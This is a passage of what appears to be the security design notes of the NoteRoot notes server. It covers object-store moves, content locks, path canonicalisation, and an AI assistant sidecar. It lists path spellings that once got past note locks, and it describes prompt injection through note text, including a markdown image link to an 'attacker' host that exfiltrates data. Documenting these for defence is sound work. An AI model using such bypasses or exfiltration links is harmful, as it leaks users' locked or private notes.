copy cannot drift. Every object is read back and compared by size and sha256
before the switch is queued; the source is never modified. Encrypted notebooks
are copied as the ciphertext they already are (never decrypted, no key needed).
The local cleanup removes only regular attachment files under a notebook's
resource directory, rebuilds each path from a validated 64-hex name, never
follows a symlink, and unlinks a file only when the store's copy has the same
size and both sides hash equal (sealed files of encrypted notebooks never hash
to their name, so the name is not the test); the object store is never written
by it. A symlink planted in the notebook directory is skipped by the source view
and the cleanup. A FIFO or other special file put where an attachment is
expected cannot block a read: the files are opened non-blocking and only a
regular file that is still the one checked is read. The fresh-install rule
fails closed: a vault that cannot be read counts as having notes, so the notes
are never sent to the object store on the strength of a failed read. Cancelling
a move leaves the notes already copied in the bucket; NoteRoot never deletes
from the object store, so the owner removes them there if unwanted. The cheap
checks behind the ask state of `GET /api/v1/storage/mode` (the walk of the
notebooks and the request to the store) are cached for about 15 seconds so a
polling page cannot make the server walk the disks and call the store on
every request. "Keep them here" and the fresh-install rule are recorded in
`storage-mode.json` (0600), which holds no secret.

## Moving notes back to local disk (#359)

The reverse move reads the object store with the server's own credentials and
writes into the notebooks' directories, so the new surface is the mapping of
store keys to file paths: a hostile or damaged store must not be able to write
outside a notebook's directories, through a link, or over another file than the
key names. The sink therefore accepts only the canonical key of a note, a trash
name or an attachment sha (the same predicates hydration uses; a different
spelling of the same file is refused), refuses dot segments, escapes and
separators, walks every directory one component at a time and refuses a symlink
or a non-directory on the way and a link or directory in the file's place, and
never opens a file through a link. Writes go to a hidden temp file in the
target directory (a planted link in the temp's place is removed, not followed),
are fsynced and renamed, so a kill leaves the old file or the whole new one;
an existing file is replaced only after the new bytes were completely
written. The store is only read (`ReadOnly` wrapper; a test counts zero put and
delete requests) and the source marker must be this server's own id. Free
space is checked before anything is recorded so a full disk cannot be reached
by a start, with a margin of 5 % or 256 MiB, and again on resume. Sealed
objects of encrypted notebooks are copied as they are. Responses and logs carry
counts and reason codes only. The copy in the store is never deleted by
NoteRoot, so notes the owner no longer wants there must be removed by them.

Review round 1 closed these: a sealed id for a notebook that is not encrypted
is refused (a damaged or hostile store could otherwise flip it to the opaque
layout); the opaque-layout marker is written through a temp file and a rename
and never through a link planted at the manifest's name; the hidden temp files
of a killed or cancelled run are removed at the start and end of every run;
creates, renames and removes go through an `os.Root` on the notebook directory,
so a folder swapped for a link between the check and the write cannot take a
write out of the notebook directory. Disk failures are reported as such
(`local_write`, `insufficient_space`), not as a store failure. A start that
would overwrite differing local files needs the owner's explicit `replace`.

Known residuals: (1) a local actor who can write in the notebook directory and
swaps a folder for a link to another folder inside the same notebook directory
between the check and the write can redirect one write there (the root
confines it to the notebook, it cannot be closed without a kernel-level
no-follow walk on every platform); that actor can already edit the notes. (2)
Differing local files that the owner confirmed are replaced without a backup
copy; bytes are not re-hashed against the sha name of an attachment. (3) A
same-size local file with other bytes is replaced but not counted in
`replacedObjects`. (4) The store's copy of a note deleted in external mode
whose store delete failed is written back (a reconcile was not run first).
(5) A symlinked note file makes a run fail with `error`: the sink refuses a
non-regular file in the place of a note.

## Moving one notebook at a time (#360)

- **Wrong notebook switched.** The switch is keyed by notebook id taken when the run ends (`Deps.BookIDs`), and a slug that no longer maps to a notebook fails the run before anything is queued. A rename or delete of a notebook in scope is refused (`423`) until the restart; a notebook that was not in scope can be renamed and its mode follows its id.
- **Data loss by a mixed cleanup.** The cleanup removes local attachment copies only for notebooks whose mode is `external` (`externalBooks`), each one compared with its store copy first. A notebook kept on disk holds the only copy of its attachments and is never touched.
- **Writes reaching the wrong place.** Every per-notebook decision uses the same function (`noteRemoteFor`), so a note is written to the store or the disk, never half and half; the object-store client is not resolved for a notebook on disk (see the fingerprint note below), and a store outage (read-only mode) does not stop writes to the notebooks on disk.
- **Input.** `notebooks` slugs are validated against the registry before use (`404 no_such_notebook`), deduplicated, and never used to build a path; the error lists only the caller's own slugs. Responses carry counts, codes and slugs, no key, endpoint or credential.
- **Deleted content coming back.** A notebook moved back to disk leaves its objects in the store (noteroot never deletes from the store), and deleting it does not purge them; the owner removes them in the bucket. A new notebook that would live in the store under the same slug is refused with `409` while objects are under that prefix, so it cannot silently adopt them. Not covered: a disk notebook of that slug moved to the store later meets the old objects like any move into a prefix that is not empty.
- **Stale mode entries.** An entry for an id no notebook has is ignored by every decision and is removed from the file when a notebook is deleted and at the next start; an id that is not in the manifest's format makes the file (or the pending change) refused, so a hand-edited file cannot inject an odd key.
- **What a notebook on disk still shows the store.** No note, attachment or key reaches the store client for it. The slug and the key fingerprint (a hash, not the key) of each encrypted notebook are recorded under its slug when the client is first opened, because a later attach of a location checks them; this includes notebooks kept on disk.
- **Residual (accepted).** The mode file lists notebook ids next to `external` or `local`; it is private (0600) and holds no secret. A guard keyed on the URL covers the documented write routes; a future route that takes a notebook slug in its body must be added to `notebookOfWrite`. `TestNotebookOfWrite_coversEveryWriteRouteOfTheMux` walks the routes of `server.go` and fails when a write route with `{slug}` is not recognised, or a write route without it is not on the list of notebook-free routes.

## Path canonicalisation before a lock decision (#363 review, SEC-10, SEC-11)

Older releases (before 0.7.0+11) looked a content lock up on the raw `path` the
client sent, while the vault resolves the file with `vault.Rel` (trim, `\` to `/`,
`path.Clean`). Any spelling that differs, `a/./secret.md`, `a/secret.md ` (trailing
space), a leading space, a tab or newline at either end, `a\secret.md`,
`a/x/../secret.md`, answered 200 with the content of a note-locked note while the
canonical path answered 423 (SEC-11, High, present in older releases). The same
spelling defeated the comment checks, which tested `_comments` on the raw string
(SEC-10). Folder and notebook locks were not affected by dot segments, only by the
spellings that changed the lookup key.

Decision: one function, `canonPath` (`internal/httpapi/canonpath.go`), applies
`vault.Rel` and is the only way a lock decision gets its path: `lockState.check`
(so `allows`, `lockBlocked`, the export, search, tree and import filters),
`lockGuard`, `lockGuardDir`, `commentGuard`, `commentHidden`, `lazyHider.hide` and
the closed hider. `""` stays the notebook root. A path the vault refuses is never looked up under its raw form: a request
answers `400 invalid path`, a filter hides the path (fail closed). A middleware
(`canonicalQueryPaths`) also rewrites the `path` query parameter of every
`/n/{slug}/` and `/api/v1/n/{slug}/` route before routing, so the bearer scope
check, git history and diff and the vault see the string the lock saw; a path it
cannot canonicalise is passed on as sent and refused downstream. Whitespace and
backslashes are not rejected: the vault treats them as the same file, so the
lock treats them the same way. A name that really differs (`a/ b.md` with a space
inside a segment, a literal `%2e` segment, another letter case) is another file.
Folder routes now check `dir/`, so a folder lock also covers deleting, moving or
creating that folder itself and deleting it from the trash (these were checked as
`dir` or not at all). A matrix test (`canonpath_test.go`) runs about 25 spellings
across note, raw, history, diff, versions, note export, archive, selection, put,
delete, edit lock, move and folder routes for a note, a folder and a notebook lock,
and the comments of a locked note: every answer is 423, 404 or 400 and never the
content. Search also hides every comment when the lock state cannot be read
(SEC-12, fail closed, as the comments list does).

Trailing slash rule (SEC-13, High, found in the r3 fix itself): the first
`canonPath` kept a trailing `/` as the folder-lock marker, so `a/secret.md/`,
`a/secret.md/./`, `a/secret.md//`, `a/secret.md/ ` and `a/secret.md/x/../` were
looked up as a folder (the note lock `a/secret.md` is not an ancestor of a folder
target) while `vault.Rel` strips the slash and reads the file: note, raw and
exports answered 200 with the locked text, and the comment checks passed the same
way for `a/_comments/ID.md/`. Rule now: `canonPath` never returns a trailing `/`,
so every request-supplied note path (lockGuard, `allows`/`check`, `lockBlocked`,
commentGuard, commentHidden, lazyHider, search and export filters, import entries,
the `path` rewritten by `canonicalQueryPaths`) is decided on the file the vault
reads. The folder form `dir/` comes only from `canonDir`, used by `lockGuardDir`
(folder create, move, delete, trash delete), the tree walk (`lockBlockedDir`)
and the lock routes for a folder lock (`allowsDir`, `lockGuardDir`): a client
cannot make a note take that form. A slash spelling of a note is therefore not
rejected, it gets exactly the answer the plain path gets (423 locked, 200 once the
session opened it), which also keeps the status git answers the same for every
spelling. The matrix adds `/`, `/./`, `//`, `/ `, `/x/../`, `\` and `\\` suffixes
and runs on every route including the comment path of a locked note and the
writes (PUT, DELETE, move, rename), on a server whose notebook breaker cannot
open, so a 500 cannot mask later results. The same matrix found that a hidden
comment could be moved to an unlocked path and read there, or written or deleted
without opening the lock of its note: move, PUT and DELETE now run `commentGuard`
(404) too.

Residual: the tree walk keeps a node whose name the vault refuses (it cannot be
opened anyway).

## Freehand drawing (#354)

The pad draws on a canvas in the page and hands the browser's own PNG encoding
(`canvas.toBlob('image/png')`) to the existing upload, so it adds no server
route and no new parser. The resource policy still decides what is stored: the
file is `image/png`, SVG stays refused, and the size limits apply as for any
upload. Strokes are numbers only (colour and size are picked from fixed lists;
anything else falls back), they are capped (2000 strokes, 5000 points each),
and nothing is kept in `localStorage` or sent anywhere before the user presses
Insert. An unsaved drawing is lost on cancel; it is not written to the crash
pads. After Insert a drawing is uploaded like any image, so it goes to Slink when
that integration is on for images.

Decision (#359 QA-2.1): a same-size local file whose bytes differ from the store copy is replaced without the `replace` confirmation: the plan compares sizes only, because comparing bytes would download every object twice. This is accepted because in external mode the store is the source of truth and the local files are its cache; edits made on the disk behind the app are not supported. The confirmation still covers every file of another size.

Residuals of the #359 security review (Low, accepted): emptying a sealed notebook's `.nr-manifest` after a move back can lose explicit empty folders and may pick another winner for notes that share a path (the index is rebuilt from the sealed headers); `resetNames` and `SweepTemps` act on paths a local actor with write access to the vault could redirect by swapping a parent directory or the manifest for a symlink within the notebook; the manifest is not marked when an existing sealed note is replaced, so its cached index stays stale until the next rebuild.

During a scoped move (#360) only writes about a notebook in scope are paused; writes that name no notebook (creating a notebook, the sidebar and S3 probe endpoints, the Karakeep and Slink handlers) stay open, as they touch none of the notebooks being copied. A move of every notebook with no per-notebook modes is the whole-server move and pauses every write as before.

## Note history, diff and versions (#388)

`GET note/history`, `note/diff` and `note/at` read git. Decisions:

- `history` and `diff` call `lockGuardTree` after `lockGuard`, so a path under a
  closed folder lock is refused like any other read of it.
- `note/at` reads through `git.ShowFile`, which uses `cat-file` on `<hash>:<path>`
  and answers only a blob: a folder (a path ending in `/`, or a tree) is refused,
  because `git show` of a tree lists its entries. Blobs over 8 MiB are refused.
  The path read is the canonical one the lock decided on.
- `from` of `diff` may be `<hash>^`; the hash part must still be a full commit
  hash (`isGitHash`), so no value that starts with `-` reaches git.
- `diff` and `at` answer `409` for an encrypted notebook.

## Boot guard (self-repair of the service worker)

`lib/boot-guard.js` is a classic script that the service worker never serves or caches. After a load failure of an app script, or 20 seconds without `booted()`, or on `?nr-reset=1`, it unregisters the origin's service workers, deletes caches named `noteroot-static-*` (on `?nr-reset=1` also `noteroot-offline-*`) and reloads (at most 2 attempts per 10 minutes, counted in sessionStorage, then a plain text note). It never touches IndexedDB, localStorage or cookies, so drafts, the outbox and the device key stay. Offline it does nothing. Worst case for an attacker who can make a script fail to load: the app files are downloaded again; the sealed offline note copies survive an automatic repair (they cannot be rebuilt while the server is unreachable) and are cleared only by the manual `?nr-reset=1` while the browser is online, which refetches them. While the browser is offline the manual reset clears only the app files and keeps the sealed offline copies, so a link from another site that carries the parameter cannot wipe the offline copies of a user with no connection. There is no loss of unsynced work and no new network request.

## Comments on selected text (#363)

A comment is an ordinary note (`DIR/_comments/ID.md`) linked by a wikilink, so it
adds no new input path. Its body goes through the same Markdown renderer and
bluemonday policy as every note; the popup inserts only that server-rendered,
sanitised HTML, and everything else (editing, titles, quotes, list rows) is set
with `textContent` or `textarea.value`. The class and `data-comment` of a link
come from a validated path through DOM APIs, never from an HTML string.

The `quote` (at most 200 characters of the commented text) is copied into the
comment's frontmatter, the index and search. It sits in the same notebook under
the same protection (encryption, locks, offline exclusions) as the note it came
from. Logs carry counts only, never quotes, titles or paths.

Content locks are path based and a comment lives in `DIR/_comments`, outside a
note-level lock on the commented note, so a comment does not inherit that lock
(the folder case only works while the comment stays in the locked folder).
Decision: comments are not available on a note covered by any content lock
(note, folder or notebook), opened or not. The browser checks the lock status
before it offers Comment and Attach comment and again when it saves, and writes
neither quote nor comment text for a locked note (toast "Comments are not
available on locked notes"). The server backs this up for a comment that exists
anyway (moved, imported, made before the lock): a comment is hidden from the
comments list, from search, from `GET note` and `GET raw`, and left out of a
single-note export when any note that links to it, per the index backlinks, is
behind a lock this session has not opened (a session that opened the lock sees
it). A hidden comment answers 404 like a missing note; an index that cannot be
read fails closed whenever the notebook holds a lock. A comment nothing links to
is an orphan and is not covered.

Round 2 (read route audit). The same rule (`commentGuard`, or `commentHider` for
a walker, right after `lockGuard`) now holds on every other reader of a comment:
note history and diff, the single-note HTML and archive export, a trashed note's
preview, the multi-select export, the notebook exports (tar, HTML zip and the
archive an export job builds, which skips the hidden comments as they are when the
job is created), the `outgoing` and `backlinks` panels of a note, the tags
listing, the duplicates list, the attachment refs and the Karakeep bookmark list.
`TestCommentLock_everyGetRouteIsCheckedOrClassified` parses the GET routes of
`server.go` and fails when a new one is neither checked nor classified. A trashed
comment has lost its links, so its preview is hidden while any content lock of the
notebook is closed; a note from the trash is also held to the lock of the place it
came from. When the lock state, the lock list or the index cannot be read, every
comment is hidden and the comments list is empty (fail closed, unlike a plain
note, which lockGuard serves when the state database is unreadable). The index
check is throttled (`indexRefreshTTL`, 2 s): a link added to a locked note by a
file edit behind the server's back can leave its comment readable for up to 2 s;
every write through the API refreshes first, so the window only matters for edits
on disk.

Residual after the audit: backups carry the plain files by design (the lock is
advisory, see above); the wikilink resolver answers a path only (the notebook
exports, the plugin note store and the other bulk routes are covered by the
#372 section below). These
read routes carry no note text and stay as they are: `GET /n/{slug}/trash` (lists
the original path of a trashed note, a comment as its id, no title or text),
`GET /n/{slug}/plugins/panels` (specs a plugin computes), and the attachment
routes `GET /n/{slug}/resources`, `GET /n/{slug}/resources/stats`,
`GET /n/{slug}/resources/{sha}`, `GET /n/{slug}/resources/{sha}/thumb`,
`GET /n/{slug}/resources/{sha}/poster`, `GET /n/{slug}/resources/{sha}/presign-read`
and `GET /n/{slug}/resources/{sha}/verify` (attachment bytes and names, not
notes). The comments list and the per-comment checks cost one indexed backlinks
query per comment in a notebook that holds a lock.

Residual that remains: a comment moved out of a locked folder is guarded where the
server follows backlinks (all of the above); moving a single note
out of a locked folder leaves its comments in the old folder. Importing a single
note archive applies the lock to the note and to every comment in it, in a dry
run too; a blocked path is an error entry and is not written, and answers the
same whether or not its content is identical. An archive carries at most
`maxArchiveComments` comments and a bounded number of bytes of them, and a
comment file must be named after the `id` in its frontmatter. The comments
endpoint checks the lock per path. An encrypted notebook covers comments
like any other note.

## Content locks on bulk routes (#372)

The review of #363 found that notebook import, folder move and delete, the
whole-notebook export and the plugin note store did not apply note and folder
locks, although they existed before #363. They now do; the route-by-route
behaviour is in [api.md](api.md#content-locks-and-bulk-routes). The design in short:

- One decision per path, on the canonical form (`canonPath`, as for every other
  route). A request reads the lock list once (`lockGate`) and decides every note
  in memory, so a notebook without a closed lock costs one list read, no index
  open and no per-note query.
- Import (SEC-14): every entry of `POST import`, an import job's `complete` and
  `POST import/archive` is checked before the vault is read. A locked entry is an
  `error` entry with one message for identical and for different content, in a
  dry run too, so there is no oracle on locked content and nothing is written
  under a lock. The bundled history waits until no lock is closed.
- Folder routes (SEC-15): a move, delete, trash restore or trash delete of a
  folder is refused with `423` when it covers a lock the request has not opened
  (the lock store's prefix listing, `LocksUnder`), or its destination does.
  Single restore from the trash is held to the lock of the place the note came
  from. Locks are not re-keyed with a folder (out of scope): a request that
  holds every lock under a folder may move it and leaves the locks behind at
  the old paths; the user relocks the new place.
- Export (SEC-16): notes behind a closed lock are left out and only counted;
  the git history bundle holds every note, so it is omitted while any lock is
  closed for the request, and the response says so. An export made with every
  lock open is complete.
- Lists (SEC-17): tags, duplicates, attachment refs, Karakeep bookmarks, the
  folder preferences list and the `backlinks`/`outgoing` panels of a note do not
  list a note or folder behind a closed lock; the plugin note store sees only
  paths no lock covers, whoever is signed in (a plugin has no session), and
  `PUT folder-prefs` checks the folder lock.
- Cancelled request context (SEC-18.1, SEC-18.2): a client controls its own
  request context (disconnect, half-close, timeout), so no lock decision may
  depend on it. Every lock read runs on `context.WithoutCancel(r.Context())` with
  a 10 s bound (`lockStateContext`; the plugin store and its lock cache use a
  background context of their own), and `state.OpenDB` never treats a context,
  busy or I/O error as corruption: only SQLite's CORRUPT or NOTADB codes or a
  failed integrity check quarantine the file (`state.db.corrupt`, rebuilt empty).
  Before this, one request with a cancelled context destroyed every lock and
  session of the notebook, and a half-closed connection read locked notes,
  trashed them with a folder delete and probed them through the import dry run.
- Lock state unreadable (SEC-18.3, SEC-19.1): everything fails closed. Bulk
  reads, lists and search show nothing, imports, the folder routes and the
  one-note routes (`lockGuard`: read, write, delete, raw, history, export,
  rename), the tree, lock set and remove answer `503 lock_state_unavailable`, the
  plugin store errors, attachments get `no-store`, the trash retention sweep is
  skipped. The one-note routes used to fail open so that a damaged state.db
  stayed usable; a client could bring the open about by load alone (a flood of
  ordinary requests queued behind the per-path open lock, whose full integrity
  check ran on every request, until the 10 s budget ran out) and read a locked
  note. Now the integrity check runs once per path per process (SEC-19.2, repeated
  after a failed open), the wait for the open lock honours its context and the
  10 s of the reads starts after it, and any failure is a refusal. Availability
  trade-off: a notebook whose state.db cannot be read answers 503 on guarded
  routes, locks or not, until the owner fixes it (the WARN `lock state
  unavailable` names the `reason`; see [api.md](api.md#content-locks-and-bulk-routes)).
  A notebook with no state.db, or one quarantined and recreated empty, has no
  locks. The table is in [api.md](api.md#content-locks-and-bulk-routes).
  Every guard fails closed, including a second, independent open inside one
  request: the comment notes of a single-note export are left out and a note
  import answers 503 when that second open fails (SEC-20.1, SEC-20.2); none
  of them assumes that an earlier successful open still holds.
- Plugin lock cache (SEC-19.3): a load of one notebook's lock list never blocks
  another notebook or a lock change (per-notebook load slot, bounded wait).
- External overwrite of state.db (SEC-19.4, residual): `state.OpenDB` quarantines
  a file SQLite reports as corrupt, and wipes its locks with it. A non-atomic
  overwrite from outside (copying a backup over state.db in place while the server
  runs) can read as corrupt half way. It is not client-triggerable. Restoring
  state.db must be an atomic rename of a complete file (write it beside the
  target, then `mv` it over; or stop the server first), never an in-place copy.
- Trash: a single trash delete and emptying the trash need the locks of the
  place the note came from (all locks for the whole trash), as a restore does.
  The retention sweep skips entries whose place is under a lock (QA-2.1); they
  expire once the lock is removed.
- Lock paths are case-sensitive, like the vault on Linux; on a case-insensitive
  filesystem a lock can be bypassed by another spelling of its path (SEC-18.8,
  documented, not canonicalised: the supported platform is Linux).
- The export skipped count (header, job `skipped`) is a count only; it reveals
  whether a note exists at a path inside a locked folder for a selection of that
  one path (SEC-18.4, accepted). An export job's archive, built while the
  requester held the locks, stays downloadable by its id and token until the job
  expires (SEC-18.5, residual); moving a folder whose lock is open leaves its
  locks at the old paths (SEC-18.6, residual, documented above).

Residuals, unchanged by design: the lock stays advisory (files, git, the search
index and backups are plaintext; the backup and the offsite copy include locked
notes); a lock that is open for the request opens everything it covers, including
for a move or a delete of its folder (the locks stay at the old paths); the
wikilink in a note's own text still names a locked target; a plugin or a hook
receives the path of a note that changed (event payloads) whether or not it is
locked; the notebook rename does not touch locks (they live in the notebook's own
state database, the unlock cookie is per slug and is dropped with the old name).

## Voice recordings (#94)

- The microphone is requested only after a click on Record, never at load, in the background or from a
  plugin frame: every response sends `Permissions-Policy: microphone=(self), camera=(), geolocation=()`.
  A reverse proxy must not replace it with `microphone=()`.
- Nothing leaves the device before Save or Insert after Stop: no streaming, no timeslice upload, no
  draft in IndexedDB (memory only). The one `localStorage` trace: a take larger than one upload chunk keeps
  `noteroot_upload_<slug>_<sha>` (an opaque upload id and the content hash, no audio bytes) until the upload
  is stored. Every exit stops the tracks, also when a track ends by itself (the take is kept for preview);
  Pause keeps the microphone open, so the browser indicator stays on until Stop or Discard. A closing tab
  with a take asks first, but `pagehide` (also a bfcache navigation) discards it without asking (accepted). The file name holds local time only; device labels and audio details are not logged.
- No transcription and no third party: Slink never receives audio. A stored recording is a normal
  attachment (content-addressed, sealed in encrypted notebooks). A content lock hides the note and its
  attachment listing (refs), not the blob itself: the resource routes need the 256-bit sha, which only
  appears in the locked note (unchanged since earlier releases).
- Hostile or polyglot audio: only allowlisted types are accepted, and their first bytes must match the
  declared container (webm, ogg, mp4, mp3, wav, flac) on direct, chunked and presigned uploads, URL fetch and
  archive import (415 otherwise; an archive member is skipped). The presign confirm fails safe: a rejected
  object is deleted only on a real mismatch and only when no committed entry owns the sha; a failed ownership
  lookup counts as owned, and a store or journal read error is a 503 that deletes and commits nothing.
  Release note: `audio/*` types outside the list (`.aiff`, `.mid`, `.wma`, `.amr`, raw ADTS `.aac`) now get 415. Serving keeps `nosniff` and
  `Content-Security-Policy: sandbox`; stored `audio/*` outside the allowlist is a download.
- Residual: EBML is shared by WebM audio and Matroska video, so the declared type decides; a video file
  uploaded as `audio/webm` plays in an `<audio>` element and nothing more.
- Resource exhaustion: client caps of 30 minutes and 25 MiB; server 50 MiB per file and the quota.

## AI assistant sidecar (#237/#238; built in #239-#244, #378, #379)

The sidecar is built and opt-in. It is off unless `NOTEROOT_AI_URL` is set (without it the AI proxy routes do not exist) and, once on, it indexes only the notebooks the owner allowlists (default none). There is no default generation provider: with `[ai.provider]` absent there is no generation and no outbound call. A cloud provider and a non-loopback embedder each need an explicit opt-in. The sidecar ships in the image as `noteroot-ai` (#378) but is a separate process that runs only when started on purpose. What stays open is an owner decision, not a missing control: which notebooks may send chunks to a cloud provider or a remote embedder, and their retention and training terms (ADR 0016).

The sidecar's indexing phase (#240) and chat backend (#241, `cmd/noteroot-ai`) are built, and so are the panel and write-back (#243, see "Saving an AI answer" below). Chat (#241): the FTS query is built from letters and digits only, quoted and joined with OR, so no syntax character reaches `MATCH`; every selected chunk (at most 12) is re-read through `GET raw` before the prompt and each cited note once more before a citation, noteroot unreachable means refusal, and locked text is asserted never to reach a stub provider at note, folder and notebook level; no `[ai.provider]` means no generation and no socket, a loopback provider is dialed at loopback addresses only, a cloud one needs https and a per-notebook `allow_provider`, redirects are not followed so the key stays at its origin, and a provider body is never kept in an error; notes and the question are wrapped in delimiters that note text cannot close or forge; model output is stripped of HTML, remote images, scheme links and bare URLs line by line before it leaves, citations are kept only for retrieved notes that still exist, and the model has no tools and chat no write path; the per-day run cap is counted from the ledger so a purge cannot reset it, the per-month USD cap and token caps are checked before the request leaves (429), cancellation reaches the provider, and logs carry ids, lengths, counts and cost only. Implemented and tested there: shared-secret check on every route in constant time, loopback or 0700 unix socket bind only, a loopback-only embedder unless `allow_remote` (startup warning), allowlist default none and a token required, refusal to index unless `encrypted` is an explicit false (absent, unknown, true or an API error refuse), immediate purge on 423/403/404 (rows, vectors and citing runs) with a revalidating search, webhook HMAC over the raw body with a body size cap and delivery dedupe (a hint only; the sweep is the correctness path), a token rejection stops indexing with no retry, and logs carry no token, secret or note text. The noteroot side shipped in #239 and is off unless `NOTEROOT_AI_URL` is set: the proxy hop (fixed route list, a fresh header set so Cookie, Authorization, identity and client secret never pass, forced `Content-Type` and `nosniff`, no `Set-Cookie`, loopback or 0700 unix socket only, rate limits on `POST /chat` and `/index/reconcile` keyed on the authenticated identity (never the cookie value, so rotating a fake cookie in forward or none mode buys nothing), capped concurrent streams (per identity and global), 64 KiB body and time caps, 423 for locked, encrypted notebooks refused), AI-labelled tokens (mandatory expiry, fixed scope set, refused for an encrypted notebook and once it is encrypted later), the explicit `encrypted` flag on the tree, and server-side frontmatter validation of AI writes under `ai/`. The rest records the boundaries the design requires (sections 5.1 and 11 of the AI assistant design doc, ADR 0016).

- **Note content is untrusted input to a model (prompt injection).** Any note, including an imported or clipped one, can carry instructions. Retrieved chunks are wrapped in delimiters and declared data, instructions inside them are never followed, and the model has no tools, no network and no way to start runs. The blast radius is one markdown file under `ai/` that the user sees before clicking Save. The model never supplies a path: the sidecar derives it and the token scope enforces it again on the normalized path (the qualifier fix shipped with ADR 0008).
- **Sidecar token scope.** One bearer token per notebook with exactly `note:read`, `tree:read`, `search:read` and `note:write:ai/*`. Revoke is a soft revoke through the token delete endpoint; there is no rotate, so mint, switch, revoke.
- **Browser hop.** The browser reaches the sidecar only through a noteroot proxy route (session and CSRF checks apply). The sidecar listens on loopback or a unix socket and rejects requests without the shared-secret header; otherwise any web page could fire a cross-origin POST at it and spend the provider budget.
- **Credentials.** The provider key lives only in the sidecar environment, never in noteroot, `ai.db` or logs. The webhook and proxy secrets follow the same rule. `Authorization` goes only to the configured noteroot origin.
- **Egress.** Only the provider host, the embedder and noteroot (an allowlist for deployments). The embedder URL defaults to loopback or a unix socket, because indexing sends every indexed note to it, not 12 chunks. A non-loopback embedder needs an explicit opt-in setting, a startup warning that the whole vault is sent there, and is shown in health and the panel. Generation sends the question plus up to 12 retrieved chunks to the provider. There is no default generation provider: with `[ai.provider]` absent there is no generation and no outbound call. A cloud provider needs an explicit per-notebook opt-in recorded by the owner. Which notebooks may send chunks, and the provider's retention and training terms, are an open owner decision (ADR 0016); nothing is sent to a cloud provider or remote embedder until the owner opts in. Sensitive folders belong in `ignore`. Logs carry ids and lengths, never question or note text.
- **Content locks (note, folder, notebook; #91, #363, #372).** A token gets 423 per path while the notebook stays open, and a lock can appear after a note was indexed. The sidecar purges a path from `ai.db` immediately (chunks, vectors, cached text, and `run` rows citing it) on any 423, 403 or 404 read; a notebook-wide 423 purges the notebook. Before a prompt is built, and before a citation or a save, every selected chunk's note is revalidated through the API (read succeeds, not locked); a failure drops and purges the chunk. If noteroot is unreachable, chat refuses to answer from the index. Locked text never reaches the provider and is never laundered into `ai/`. Acceptance tests per lock level (notebook, folder, note): lock after indexing, then assert no chunk is returned and `ai.db` holds no row for it within one request, independent of the sweep (tickets #240, #241). The sidecar re-lists the notebook inside the request that saw a lock, 403 or 404, runs SQLite with `secure_delete`, and truncates the WAL after every purge, so purged text is not left in `ai-<slug>.db` or its `-wal`.
- **Encrypted notebooks fail closed.** noteroot decides, not the sidecar: a token labelled for AI cannot be minted for an encrypted or redacted notebook, and the indexer refuses any notebook whose listing is flagged encrypted. Only notebooks the owner enables explicitly are indexed (allowlist, default none). A missing or unknown `encrypted` flag counts as encrypted and the sidecar refuses to index (test: `flag missing = refuse`, #240); indexing needs both the noteroot signal and an AI-labelled token, which are noteroot work to land before any indexing phase (#239/#240). Turning encryption or a lock on later purges that notebook from `ai.db`.
- **Model output is untrusted.** An injected note can make the answer carry `![](https://attacker/?d=...)`, links or HTML. Output is rendered through the sanitizing markdown renderer: no remote images or auto-loaded links, raw HTML stripped, external links `rel="noreferrer noopener"`. Citations are kept only for notes in the retrieved set and that still exist. Saved frontmatter is built by sidecar code from validated fields with a YAML encoder (tests for newline, `---` and `:` in the question), never from model text, and noteroot validates it server-side on `ai/` writes (#239).
- **Proxy hop hardening.** Fixed route allowlist `/n/{slug}/ai/*` for a configured slug, mapped to fixed sidecar routes; `/hook` is never reachable from the browser. The proxy strips Cookie, Authorization, forward-auth identity headers and any client-supplied secret header, adds only the shared secret (constant-time compare) and the request id, forces the response `Content-Type` to `text/event-stream` or `application/json` (anything else is refused), sets `X-Content-Type-Options: nosniff`, drops `Set-Cookie` and keeps noteroot's CSP. Unix socket mode 0600 in a 0700 directory, or loopback; a non-loopback bind is refused at startup. Rate limits on `POST /chat` and `/index/reconcile` keyed on the authenticated identity, a cap on open streams per identity and in all, upstream trailers dropped, the socket directory must be owned by the noteroot user and the socket name plain, a TCP upstream is dialed only at a loopback address (also after name resolution), plus body-size and time caps. The webhook handler verifies HMAC over the raw body in constant time with a body size cap.
- **Unreviewed AI text.** A note carrying `source: ai` or the tag `ai-unreviewed` is never indexed inside `ai/`, and outside `ai/` only after Mark reviewed removes both. Moving a note out of `ai/` strips neither, so the indexer ignores it until reviewed; otherwise poisoned text would be indexed and cited as the user's own.
- **AI token tree on an encrypted notebook.** A token labelled ai may call `tree` on an encrypted notebook only to read the flag: the answer is the root node with `encrypted: true` and no children, so no path or title is disclosed.
- **Accepted: an AI token can overwrite `ai/`.** `note:write:ai/*` lets the token overwrite or delete any note under `ai/`, including one a human edited. Accepted, owner-visible decision (ADR 0016); history and trash keep the earlier versions. Frontmatter values are single-line and reject line and paragraph separators and bidi or format controls, so provenance cannot be spoofed in display.
- **Token lifetime.** AI-labelled tokens carry a mandatory expiry; revoke on decommission (soft revoke, no rotate).

Data held by the sidecar (indexing built, #240):

| Item | Where | Sensitivity | Retention and deletion |
|---|---|---|---|
| `ai-<slug>.db`: chunks, embeddings, cached text | sidecar directory outside the vault, file mode 0600 in a 0700 directory | Same as note content; embeddings count as content | Purged per path on 423/403/404 and per notebook on a notebook-wide lock or when the owner disables the notebook; a documented delete command removes the file. Never exported or backed up by noteroot; a backup of the sidecar directory is plaintext |
| `run` rows: question and answer text, retrieved ids and etags | `ai-<slug>.db` | Same as note content | 90 days, covering text and not only ids; deleted with a purge of any path they cite |
| `ledger` | `ai-<slug>.db` | Low (counts and cost, no text) | Indefinite |
| Sidecar token | sidecar environment or 0600 file | High | Mandatory expiry; soft revoke on decommission |
| Provider key | sidecar environment only | High | Never in noteroot, `ai.db` or logs; rotate at the provider |
| Proxy shared secret, webhook secret | noteroot config and sidecar environment | High | Same rule as the key; rotate by replacing both ends |

Status: the controls above are built. Still open for the owner (ADR 0016): the choice of provider, and the retention and training terms of a cloud provider and of a remote embedder.

### Saving an AI answer (#243)

`POST /n/{slug}/ai/chat/{run}/save` is the only write path of the sidecar. Controls:

- **Path validation.** A given or derived path must match `^ai/[a-z0-9._-]+(/[a-z0-9._-]+)*$`, end in `.md`, be at most 200 bytes and 5 segments deep, and hold no `..`, `//`, backslash, `%` or dot-leading segment. The sidecar rejects these variants before any request; noteroot also canonicalizes the `path` query globally (`ai//x.md` and backslashes become `ai/x.md`), so a variant can never leave `ai/`, and the token scope is enforced again on the normalized path. The model never supplies a path.
